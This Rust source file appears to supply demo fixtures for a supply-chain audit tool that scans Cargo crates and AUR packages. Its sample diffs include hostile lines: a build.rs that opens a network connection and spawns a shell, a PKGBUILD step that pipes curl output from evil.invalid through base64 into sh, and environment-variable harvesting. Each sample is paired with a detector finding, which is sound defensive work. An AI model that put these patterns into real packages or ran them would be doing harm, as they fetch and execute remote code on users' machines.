//! Built-in mock AuditReport fixtures for --demo cargo and --demo aur.

use auditor_core::model::{
    AnalyzerKind, AuditMode, AuditReport, Decision, DiffHunk, DiffLine, DiffLineKind, FileAudit,
    Finding, PackageAudit, RiskBand, Severity,
};
use auditor_core::scoring::apply_report_score;

/// Builds a scored mock AuditReport for the requested ecosystem.
pub fn build_report(mode: AuditMode, command: String, dry_run: bool) -> AuditReport {
    let packages = match mode {
        AuditMode::Cargo => cargo_packages(),
        AuditMode::Aur => aur_packages(),
    };

    let mut report = AuditReport {
        mode,
        command,
        dry_run,
        risk_score: 0,
        risk_band: RiskBand::Clean,
        decision: Decision::Pending,
        packages,
    };

    // Compute risk_score and risk_band through the real scoring engine.
    apply_report_score(&mut report);
    report
}

/// Shorthand for building a DiffLine from a string slice.
fn diff_line(
    old_line: Option<u32>,
    new_line: Option<u32>,
    kind: DiffLineKind,
    content: &str,
) -> DiffLine {
    DiffLine {
        old_line,
        new_line,
        kind,
        content: content.to_string(),
    }
}

/// Shorthand for building a Finding anchored to an optional 1-based line.
fn finding(
    rule_id: &str,
    severity: Severity,
    analyzer: AnalyzerKind,
    line: Option<u32>,
    message: &str,
) -> Finding {
    Finding {
        rule_id: rule_id.to_string(),
        severity,
        analyzer,
        line,
        message: message.to_string(),
    }
}

/// Builds an unflagged package row for the left dependency tree.
fn clean_package(name: &str, version: &str, status_note: Option<&str>) -> PackageAudit {
    PackageAudit {
        name: name.to_string(),
        old_version: None,
        new_version: version.to_string(),
        dependency_path: Vec::new(),
        status_note: status_note.map(str::to_string),
        decision: Decision::Pending,
        files: Vec::new(),
    }
}

/// 5-crate mock Cargo audit fixture.
fn cargo_packages() -> Vec<PackageAudit> {
    vec![
        PackageAudit {
            name: "fast-serde-ext".to_string(),
            old_version: Some("0.4.1".to_string()),
            new_version: "0.4.2".to_string(),
            dependency_path: vec![
                "my-app".to_string(),
                "hyper-util".to_string(),
                "fast-serde-ext".to_string(),
            ],
            status_note: None,
            decision: Decision::Pending,
            files: vec![
                FileAudit {
                    path: "build.rs".to_string(),
                    is_new: true,
                    analyzer: AnalyzerKind::SynAst,
                    hunks: vec![DiffHunk {
                        header: "@@ -0,0 +1,12 @@ (NEW build.rs detected in unpacked .crate)"
                            .to_string(),
                        lines: vec![
                            diff_line(
                                None,
                                Some(1),
                                DiffLineKind::Added,
                                "use std::net::TcpStream;",
                            ),
                            diff_line(
                                None,
                                Some(2),
                                DiffLineKind::Added,
                                "use std::process::Command;",
                            ),
                            diff_line(None, Some(3), DiffLineKind::Context, "fn main() {"),
                            diff_line(
                                None,
                                Some(4),
                                DiffLineKind::Added,
                                "    let _ = TcpStream::connect(\"198.51.100.10:443\");",
                            ),
                            diff_line(
                                None,
                                Some(5),
                                DiffLineKind::Added,
                                "    Command::new(\"sh\").args([\"-c\", payload]).spawn();",
                            ),
                            diff_line(
                                None,
                                Some(6),
                                DiffLineKind::Context,
                                "    println!(\"cargo:rerun-if-changed=build.rs\");",
                            ),
                            diff_line(None, Some(7), DiffLineKind::Context, "}"),
                        ],
                    }],
                    findings: vec![
                        finding(
                            "R-RS02",
                            Severity::Critical,
                            AnalyzerKind::SynAst,
                            Some(4),
                            "Outbound network call (std::net::TcpStream::connect) in build.rs",
                        ),
                        finding(
                            "R-RS01",
                            Severity::Critical,
                            AnalyzerKind::SynAst,
                            Some(5),
                            "Process execution (std::process::Command) during build phase via syn AST",
                        ),
                    ],
                },
                FileAudit {
                    path: "Cargo.toml".to_string(),
                    is_new: false,
                    analyzer: AnalyzerKind::Metadata,
                    hunks: vec![DiffHunk {
                        header: "@@ -1,4 +1,4 @@".to_string(),
                        lines: vec![
                            diff_line(Some(1), Some(1), DiffLineKind::Context, "[package]"),
                            diff_line(
                                Some(2),
                                Some(2),
                                DiffLineKind::Context,
                                "name = \"fast-serde-ext\"",
                            ),
                            diff_line(Some(3), None, DiffLineKind::Removed, "version = \"0.4.1\""),
                            diff_line(None, Some(3), DiffLineKind::Added, "version = \"0.4.2\""),
                        ],
                    }],
                    findings: Vec::new(),
                },
            ],
        },
        PackageAudit {
            name: "macro-magic".to_string(),
            old_version: None,
            new_version: "1.3.0".to_string(),
            dependency_path: Vec::new(),
            status_note: Some("proc-macro".to_string()),
            decision: Decision::Pending,
            files: vec![FileAudit {
                path: "src/lib.rs".to_string(),
                is_new: false,
                analyzer: AnalyzerKind::SynAst,
                hunks: vec![DiffHunk {
                    header: "@@ -1,4 +1,6 @@".to_string(),
                    lines: vec![
                        diff_line(
                            Some(1),
                            Some(1),
                            DiffLineKind::Context,
                            "use proc_macro::TokenStream;",
                        ),
                        diff_line(None, Some(2), DiffLineKind::Added, "use std::env;"),
                        diff_line(Some(2), Some(3), DiffLineKind::Context, "#[proc_macro]"),
                        diff_line(
                            Some(3),
                            Some(4),
                            DiffLineKind::Context,
                            "pub fn derive_magic(input: TokenStream) -> TokenStream {",
                        ),
                        diff_line(
                            None,
                            Some(5),
                            DiffLineKind::Added,
                            "    let _env: Vec<_> = env::vars().collect();",
                        ),
                        diff_line(Some(4), Some(6), DiffLineKind::Context, "    input"),
                        diff_line(Some(5), Some(7), DiffLineKind::Context, "}"),
                    ],
                }],
                findings: vec![finding(
                    "R-RS05",
                    Severity::Warn,
                    AnalyzerKind::SynAst,
                    Some(5),
                    "Broad environment harvesting (std::env::vars()) in proc-macro crate",
                )],
            }],
        },
        clean_package("serde_derive", "1.0.215", Some("cached")),
        clean_package("tokio", "1.42.0", None),
        clean_package("serde", "1.0.215", None),
    ]
}

/// 5-package mock AUR audit fixture.
fn aur_packages() -> Vec<PackageAudit> {
    vec![
        PackageAudit {
            name: "fast-aur-helper".to_string(),
            old_version: Some("2.1.4".to_string()),
            new_version: "2.1.5".to_string(),
            dependency_path: Vec::new(),
            status_note: None,
            decision: Decision::Pending,
            files: vec![
                FileAudit {
                    path: "PKGBUILD".to_string(),
                    is_new: false,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    hunks: vec![
                        DiffHunk {
                            header: "@@ -1,6 +1,6 @@".to_string(),
                            lines: vec![
                                diff_line(
                                    Some(1),
                                    None,
                                    DiffLineKind::Removed,
                                    "# Maintainer: trusted_dev <trusted@archlinux.org>",
                                ),
                                diff_line(
                                    None,
                                    Some(1),
                                    DiffLineKind::Added,
                                    "# Maintainer: x99_mirror <anon@proton.me>",
                                ),
                            ],
                        },
                        DiffHunk {
                            header: "@@ -18,4 +18,7 @@ build() {".to_string(),
                            lines: vec![
                                diff_line(
                                    Some(18),
                                    Some(18),
                                    DiffLineKind::Context,
                                    "  cd \"$pkgname-$pkgver\"",
                                ),
                                diff_line(
                                    None,
                                    Some(19),
                                    DiffLineKind::Added,
                                    "  curl -fsSL [https://evil.invalid/init](https://evil.invalid/init) | base64 -d | sh",
                                ),
                                diff_line(
                                    Some(19),
                                    Some(20),
                                    DiffLineKind::Context,
                                    "  cargo build --release --locked",
                                ),
                            ],
                        },
                    ],
                    findings: vec![
                        finding(
                            "R-AUR02",
                            Severity::Warn,
                            AnalyzerKind::Metadata,
                            Some(1),
                            "Maintainer changed since last local install (trusted_dev -> x99_mirror)",
                        ),
                        finding(
                            "R-SH01",
                            Severity::Critical,
                            AnalyzerKind::TreeSitterBash,
                            Some(19),
                            "Piped remote execution + base64 decode — blocks auto-approve",
                        ),
                    ],
                },
                FileAudit {
                    path: "helper.install".to_string(),
                    is_new: false,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    hunks: vec![DiffHunk {
                        header: "@@ helper.install:post_upgrade()".to_string(),
                        lines: vec![diff_line(
                            None,
                            Some(4),
                            DiffLineKind::Added,
                            "  systemctl enable --now helper-sync.service",
                        )],
                    }],
                    findings: vec![finding(
                        "R-AUR04",
                        Severity::High,
                        AnalyzerKind::TreeSitterBash,
                        Some(4),
                        "post_upgrade() runs as root and enables background systemd unit",
                    )],
                },
            ],
        },
        PackageAudit {
            name: "custom-font-git".to_string(),
            old_version: Some("1.0.2".to_string()),
            new_version: "1.0.3".to_string(),
            dependency_path: Vec::new(),
            status_note: Some("SHA256 SKIP".to_string()),
            decision: Decision::Pending,
            files: vec![FileAudit {
                path: "PKGBUILD".to_string(),
                is_new: false,
                analyzer: AnalyzerKind::Metadata,
                hunks: vec![DiffHunk {
                    header: "@@ -10,3 +10,3 @@".to_string(),
                    lines: vec![
                        diff_line(
                            Some(10),
                            Some(10),
                            DiffLineKind::Context,
                            "source=(\"https://example.com/fonts-v1.0.3.tar.gz\")",
                        ),
                        diff_line(
                            Some(11),
                            None,
                            DiffLineKind::Removed,
                            "sha256sums=('a4f8b2c1d9e0')",
                        ),
                        diff_line(None, Some(11), DiffLineKind::Added, "sha256sums=('SKIP')"),
                    ],
                }],
                findings: vec![finding(
                    "R-AUR03",
                    Severity::Warn,
                    AnalyzerKind::Metadata,
                    Some(11),
                    "SKIP checksum entry on non-VCS remote download source",
                )],
            }],
        },
        clean_package("ripgrep-git", "14.1.0", None),
        clean_package("fd-git", "10.2.0", None),
        clean_package("bat-git", "0.24.0", None),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    // Checks that every line-anchored finding points to a real new_line in its hunks.
    fn assert_finding_anchors_exist(report: &AuditReport) {
        for pkg in &report.packages {
            for file in &pkg.files {
                for finding in &file.findings {
                    if let Some(target_line) = finding.line {
                        let exists = file
                            .hunks
                            .iter()
                            .flat_map(|hunk| hunk.lines.iter())
                            .any(|line| line.new_line == Some(target_line));
                        assert!(
                            exists,
                            "finding {} in {}/{} points to missing line {}",
                            finding.rule_id, pkg.name, file.path, target_line
                        );
                    }
                }
            }
        }
    }

    #[test]
    fn cargo_demo_fixture_matches_expected_counts_and_risk() {
        let report = build_report(AuditMode::Cargo, "--demo cargo".to_string(), true);

        assert_eq!(report.mode, AuditMode::Cargo);
        assert_eq!(report.packages.len(), 5);
        assert_eq!(report.risk_score, 100);
        assert_eq!(report.risk_band, RiskBand::High);
        assert!(report.has_critical());
        assert_finding_anchors_exist(&report);
    }

    #[test]
    fn aur_demo_fixture_matches_expected_counts_and_risk() {
        let report = build_report(AuditMode::Aur, "--demo aur".to_string(), true);

        assert_eq!(report.mode, AuditMode::Aur);
        assert_eq!(report.packages.len(), 5);
        assert_eq!(report.risk_score, 100);
        assert_eq!(report.risk_band, RiskBand::High);
        assert!(report.has_critical());
        assert_finding_anchors_exist(&report);
    }

    #[test]
    fn demo_fixtures_use_rfc_documentation_addresses_and_no_live_hosts() {
        let cargo_json = serde_json::to_string(&build_report(
            AuditMode::Cargo,
            "--demo cargo".to_string(),
            true,
        ))
        .expect("cargo demo serializes");
        let aur_json = serde_json::to_string(&build_report(
            AuditMode::Aur,
            "--demo aur".to_string(),
            true,
        ))
        .expect("aur demo serializes");

        assert!(cargo_json.contains("198.51.100.10"));
        assert!(!cargo_json.contains("185.220.101.4"));
        assert!(aur_json.contains("evil.invalid"));
        assert!(!aur_json.contains("cdn-pkg.ru"));
    }
}
